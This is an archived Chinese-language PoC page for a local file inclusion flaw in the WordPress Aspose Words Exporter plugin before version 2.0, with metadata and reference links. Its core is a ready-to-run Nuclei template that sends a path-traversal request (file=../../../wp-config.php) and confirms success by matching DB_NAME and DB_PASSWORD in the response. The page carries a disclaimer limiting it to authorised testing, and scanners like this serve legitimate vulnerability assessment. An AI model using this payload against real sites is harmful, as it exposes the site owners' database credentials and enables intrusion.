---
title: 'aspose-words-file-download: WordPress Aspose Words Exporter <2.0 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Aspose Words Exporter
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/aspose-words-file-download.yaml
biupoc_url: https://poc.biu.life/ti/_z1fNfKk9Yg__-2Xb9r-PKE1ddwFbgPkHrFQEpdFGOEZQgB2UPMZsbev4Ujudd4z0L7eYH9cxmu3-F1mfLwzXwqZbISu1RRVF7poCRzYLksUPTb5U6q4G_hN5QTlvaLcsxddA3tZ
references:
- https://wpscan.com/vulnerability/043aa583-a81d-4565-bf65-83252b8f1f96/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/aspose-doc-exporter/asposewords-import-and-export-word-documents-20-arbitrary-file-download
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/aspose-ie-file-download.yaml
- https://s4e.io/tools/wordpress-aspose-words-exporter-local-file-inclusion
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-aspose-importer-exporter-arbitrary-file-download-2-0
- https://packetstormsecurity.com/files/131162/
- https://wpscan.com/plugin/aspose-doc-exporter/
---

# aspose-words-file-download: WordPress Aspose Words Exporter <2.0 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_z1fNfKk9Yg__-2Xb9r-PKE1ddwFbgPkHrFQEpdFGOEZQgB2UPMZsbev4Ujudd4z0L7eYH9cxmu3-F1mfLwzXwqZbISu1RRVF7poCRzYLksUPTb5U6q4G_hN5QTlvaLcsxddA3tZ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Aspose Words Exporter
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Aspose Words Exporter prior to version 2.0 is vulnerable to local file inclusion.

## PoC

```yaml
id: aspose-words-file-download

info:
  name: WordPress Aspose Words Exporter <2.0 - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: WordPress Aspose Words Exporter prior to version 2.0 is vulnerable to local file inclusion.
  reference:
    - https://wpscan.com/vulnerability/7869
    - https://wordpress.org/plugins/aspose-doc-exporter
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 1
  tags: wordpress,wp-plugin,lfi,aspose,wpscan,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/aspose-doc-exporter/aspose_doc_exporter_download.php?file=../../../wp-config.php'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450220703de9b1fa3bbb2bf390e0c888afcd45863a4bc8074385e96bc3be6b969e7540022100fd5b86b5d02bcda6537f689fac760aee34d0785deac0dcfc20398fa9232df589:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aspose-words-file-download-wordpress-aspose-words-exporter-2-0-local-file-inclusion.yaml`](../../pocs/2025/2025_aspose-words-file-download-wordpress-aspose-words-exporter-2-0-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/aspose-words-file-download.yaml
- https://wpscan.com/vulnerability/043aa583-a81d-4565-bf65-83252b8f1f96/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/aspose-doc-exporter/asposewords-import-and-export-word-documents-20-arbitrary-file-download
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/aspose-ie-file-download.yaml
- https://s4e.io/tools/wordpress-aspose-words-exporter-local-file-inclusion
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-aspose-importer-exporter-arbitrary-file-download-2-0
- https://packetstormsecurity.com/files/131162/
- https://wpscan.com/plugin/aspose-doc-exporter/
